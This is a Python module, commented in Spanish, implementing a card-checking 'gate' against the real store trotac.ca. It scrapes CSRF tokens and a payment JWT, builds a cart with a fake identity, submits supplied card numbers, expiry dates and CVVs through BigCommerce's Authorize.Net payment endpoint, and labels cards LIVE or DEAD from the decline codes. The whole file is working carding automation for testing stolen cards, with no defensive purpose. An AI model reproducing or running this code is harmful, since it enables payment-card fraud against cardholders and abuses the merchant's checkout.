"""
Gate BigCommerce + Authorize.Net — Trotac.ca (V3 - Corregido)
Sitio: trotac.ca (BigCommerce Stencil + payments.bigcommerce.com hosted forms)

PROBLEMA RESUELTO: El error "unauthorized request" ocurría porque el JWT se obtenía
demasiado pronto y la sesión expiraba antes de usarlo. 

SOLUCIÓN: Obtener el JWT en el ÚLTIMO momento posible, justo antes de enviar el pago.
"""

import asyncio
import json
import random
import re
import time
from typing import Optional

import requests

from app.core.logging import get_logger
from app.modules.gates.base import BaseGate, CheckResult
from app.utils.fakeid import generate_fake_identity

logger = get_logger("gates.bigcommerce_az")

SITE_BASE    = "https://trotac.ca"
PRODUCT_URL  = f"{SITE_BASE}/deck-plate-o-rings/"
CART_ADD_URL = f"{SITE_BASE}/remote/v1/cart/add"
CARTS_API    = f"{SITE_BASE}/api/storefront/carts"
CHECKOUT_API = f"{SITE_BASE}/api/storefront/checkouts"
CHECKOUT_URL = f"{SITE_BASE}/checkout"
PAY_BASE     = "https://payments.bigcommerce.com"

PRODUCT_ID      = "2849"
ATTRIBUTE_KEY   = "939"
ATTRIBUTE_VALUE = "2402"
CHECKOUT_SDK_VER = "1.868.0"
SEC_CH_UA = '"Not(A:Brand";v="8", "Chromium";v="144", "Google Chrome";v="144"'

USER_AGENTS = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/144.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/143.0.0.0 Safari/537.36",
]

FIXED_BILLING = {
    "address1": "123 Main Street",
    "city": "Ottawa",
    "state": "ON",
    "postal": "A1A1A1",
    "phone": "4165550101"
}

def _nav_headers(ua: str, referer: str) -> dict:
    return {
        "accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
        "accept-language": "es-MX,es-419;q=0.9,es;q=0.8,en;q=0.7",
        "referer": referer,
        "sec-ch-ua": SEC_CH_UA,
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "document",
        "sec-fetch-mode": "navigate",
        "sec-fetch-site": "same-origin",
        "upgrade-insecure-requests": "1",
        "user-agent": ua,
    }

def _api_headers(ua: str, csrf_token: str, xsrf_token: str) -> dict:
    return {
        "accept": "application/vnd.bc.v1+json",
        "accept-language": "es-MX,es-419;q=0.9,es;q=0.8,en;q=0.7",
        "content-type": "application/json",
        "origin": SITE_BASE,
        "referer": CHECKOUT_URL,
        "sec-ch-ua": SEC_CH_UA,
        "sec-ch-ua-mobile": "?0",
        "sec-ch-ua-platform": '"Windows"',
        "sec-fetch-dest": "empty",
        "sec-fetch-mode": "cors",
        "sec-fetch-site": "same-origin",
        "user-agent": ua,
        "x-checkout-sdk-version": CHECKOUT_SDK_VER,
        "x-sf-csrf-token": csrf_token,
        "x-xsrf-token": xsrf_token,
    }

def _pay_headers(ua: str, jwt_token: str, sf_csrf: str, xsrf: str) -> dict:
    """Headers para el pago final. INCLUYE los CSRF tokens para mantener la sesión válida."""
    return {
        "Accept": "application/json",
        "Authorization": f"JWT {jwt_token}",
        "Content-Type": "application/json",
        "Origin": PAY_BASE,
        "Referer": CHECKOUT_URL,
        "User-Agent": ua,
        "x-sf-csrf-token": sf_csrf,
        "x-xsrf-token": xsrf,
        "x-checkout-sdk-version": CHECKOUT_SDK_VER,
    }

def _extract_csrf_tokens(html: str, cookies: dict) -> tuple[str, str]:
    sf_csrf = cookies.get("SF-CSRF-TOKEN", "")
    xsrf    = cookies.get("XSRF-TOKEN", "")
    if not sf_csrf:
        m = re.search(r'SF-CSRF-TOKEN[="\'\s:]+([a-f0-9\-]{36})', html, re.IGNORECASE)
        if m: sf_csrf = m.group(1)
    if not xsrf:
        m = re.search(r'XSRF-TOKEN[="\'\s:]+([a-f0-9]{40,80})', html, re.IGNORECASE)
        if m: xsrf = m.group(1)
    return sf_csrf, xsrf

def _extract_jwt_from_html(html: str) -> Optional[str]:
    """Extrae JWT del HTML del checkout."""
    jwt_patterns = [
        r'(eyJ[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+\.[A-Za-z0-9_\-]+)',
    ]
    for p in jwt_patterns:
        m = re.search(p, html)
        if m:
            return m.group(1)
    return None

def _parse_payment_result(resp: dict, bin_: str, gate_name: str) -> CheckResult:
    raw = json.dumps(resp)[:500]
    status = resp.get("status", "")
    
    LIVE_ERROR_CODES = {
        "insufficient_funds", "transaction_approved", "card_velocity_exceeded", 
        "incorrect_cvc", "card_not_supported", "transaction_not_allowed"
    }

    if status in ("ok", "success", "approved"):
        return CheckResult(status="LIVE", message="Aprobada ✅", gate_name=gate_name, response_raw=raw, cc_bin=bin_)

    errors = resp.get("errors", [])
    if not errors:
        return CheckResult(status="ERROR", message=f"Status: {status}", gate_name=gate_name, response_raw=raw, cc_bin=bin_)

    first_error = errors[0]
    error_code  = first_error.get("code", "unknown")
    error_msg   = first_error.get("message", "Declined")

    if error_code in LIVE_ERROR_CODES:
        return CheckResult(status="LIVE", message=f"Válida ✅ | {error_code}", gate_name=gate_name, response_raw=raw, cc_bin=bin_)

    if error_code in ("transaction_declined", "card_declined", "declined"):
        return CheckResult(status="DEAD", message=f"Rechazada ❌ | {error_msg}", gate_name=gate_name, response_raw=raw, cc_bin=bin_)

    return CheckResult(status="DEAD", message=f"{error_code}: {error_msg}", gate_name=gate_name, response_raw=raw, cc_bin=bin_)

def _sync_check(cc: str, month: str, year: str, cvv: str) -> CheckResult:
    gate_name = "BigCommerce AZ"
    session = requests.Session()
    ua = random.choice(USER_AGENTS)
    identity = generate_fake_identity()
    email = f"test.{random.randint(100,999)}@example.com"

    try:
        # PASO 1: GET Producto (warm-up + CSRF tokens)
        logger.debug("[BCAZ] Paso 1: GET producto")
        r1 = session.get(PRODUCT_URL, headers=_nav_headers(ua, SITE_BASE + "/"), timeout=20)
        sf_csrf, xsrf = _extract_csrf_tokens(r1.text, dict(session.cookies))
        if not sf_csrf or not xsrf:
            return CheckResult(status="ERROR", message="CSRF fail", gate_name=gate_name, response_raw=r1.text[:200], cc_bin=cc[:6])

        # PASO 2: POST Add to Cart
        logger.debug("[BCAZ] Paso 2: POST add to cart")
        r2 = session.post(CART_ADD_URL, headers={
            "accept": "*/*", "origin": SITE_BASE, "referer": PRODUCT_URL,
            "x-sf-csrf-token": sf_csrf, "x-xsrf-token": xsrf, "user-agent": ua,
            "x-requested-with": "XMLHttpRequest"
        }, files={
            "action": (None, "add"), "product_id": (None, PRODUCT_ID),
            f"attribute[{ATTRIBUTE_KEY}]": (None, ATTRIBUTE_VALUE), "qty[]": (None, "1")
        }, timeout=20)

        # PASO 3: GET checkoutId
        logger.debug("[BCAZ] Paso 3: GET storefront carts")
        r3 = session.get(CARTS_API, headers=_api_headers(ua, sf_csrf, xsrf), timeout=15)
        carts_json = r3.json()
        checkout_id = carts_json[0].get("id") if isinstance(carts_json, list) and carts_json else carts_json.get("id")
        if not checkout_id:
            return CheckResult(status="ERROR", message="No checkoutId", gate_name=gate_name, response_raw=r3.text[:200], cc_bin=cc[:6])

        # PASO 4: POST Billing Address
        logger.debug("[BCAZ] Paso 4: POST billing address")
        billing_data = {
            "firstName": identity["first_name"], "lastName": identity["last_name"],
            "phone": FIXED_BILLING["phone"], "address1": FIXED_BILLING["address1"],
            "city": FIXED_BILLING["city"], "countryCode": "CA",
            "stateOrProvinceCode": FIXED_BILLING["state"], "postalCode": FIXED_BILLING["postal"],
            "shouldSaveAddress": False, "email": email
        }
        r4 = session.post(f"{CHECKOUT_API}/{checkout_id}/billing-address", 
                    headers=_api_headers(ua, sf_csrf, xsrf), json=billing_data, timeout=20)

        # PASO 5: POST Consignments (Pickup In Store)
        logger.debug("[BCAZ] Paso 5: POST consignments")
        try:
            consignment_data = [{
                "shippingAddress": billing_data,
                "lineItems": [{"itemId": carts_json[0]["lineItems"]["physicalItems"][0]["id"], "quantity": 1}]
            }]
            r5 = session.post(f"{CHECKOUT_API}/{checkout_id}/consignments", 
                        params={"include": "consignments.availableShippingOptions"},
                        headers=_api_headers(ua, sf_csrf, xsrf), json=consignment_data, timeout=20)
        except Exception as e:
            logger.warning(f"[BCAZ] Consignments falló (no crítico): {e}")

        # PASO 6: GET /checkout para obtener JWT JUSTO ANTES del pago
        logger.debug("[BCAZ] Paso 6: GET /checkout para obtener JWT (JUSTO ANTES del pago)")
        r6 = session.get(CHECKOUT_URL, headers=_nav_headers(ua, PRODUCT_URL), timeout=20)
        
        # Actualizar CSRF tokens (pueden haber rotado)
        sf_csrf, xsrf = _extract_csrf_tokens(r6.text, dict(session.cookies))
        
        # Extraer JWT del HTML
        payment_jwt = _extract_jwt_from_html(r6.text)
        if not payment_jwt:
            return CheckResult(status="ERROR", message="No JWT found", gate_name=gate_name, response_raw=r6.text[:200], cc_bin=cc[:6])

        logger.debug(f"[BCAZ] JWT obtenido: {payment_jwt[:50]}...")

        # PASO 7: POST Payment Final (INMEDIATAMENTE después de obtener JWT)
        logger.debug("[BCAZ] Paso 7: POST payment final")
        payment_payload = {
            "payment": {
                "instrument": {
                    "type": "card",
                    "number": cc,
                    "expiry_month": int(month),
                    "expiry_year": int(f"20{year}" if len(year) == 2 else year),
                    "verification_value": cvv,
                    "holder_name": f"{identity['first_name']} {identity['last_name']}"
                },
                "payment_method_id": "authorizenet"
            }
        }
        
        # IMPORTANTE: Usar los CSRF tokens actualizados en los headers del pago
        r7 = session.post(f"{PAY_BASE}/api/public/v1/orders/payments", 
                          headers=_pay_headers(ua, payment_jwt, sf_csrf, xsrf),
                          json=payment_payload, timeout=30)
        
        logger.debug(f"[BCAZ] Paso 7 response: HTTP {r7.status_code}")
        
        return _parse_payment_result(r7.json(), cc[:6], gate_name)

    except Exception as e:
        logger.exception(f"[BCAZ] Error: {e}")
        return CheckResult(status="ERROR", message=str(e)[:100], gate_name=gate_name, response_raw=str(e), cc_bin=cc[:6])

class BigCommerceAZGate(BaseGate):
    @property
    def name(self) -> str: return "BigCommerce AZ"
    @property
    def command(self) -> str: return "bcaz"
    @property
    def aliases(self) -> list[str]: return ["bz"]
    async def check(self, cc: str, month: str, year: str, cvv: str) -> CheckResult:
        return await asyncio.to_thread(_sync_check, cc, month, year, cvv)
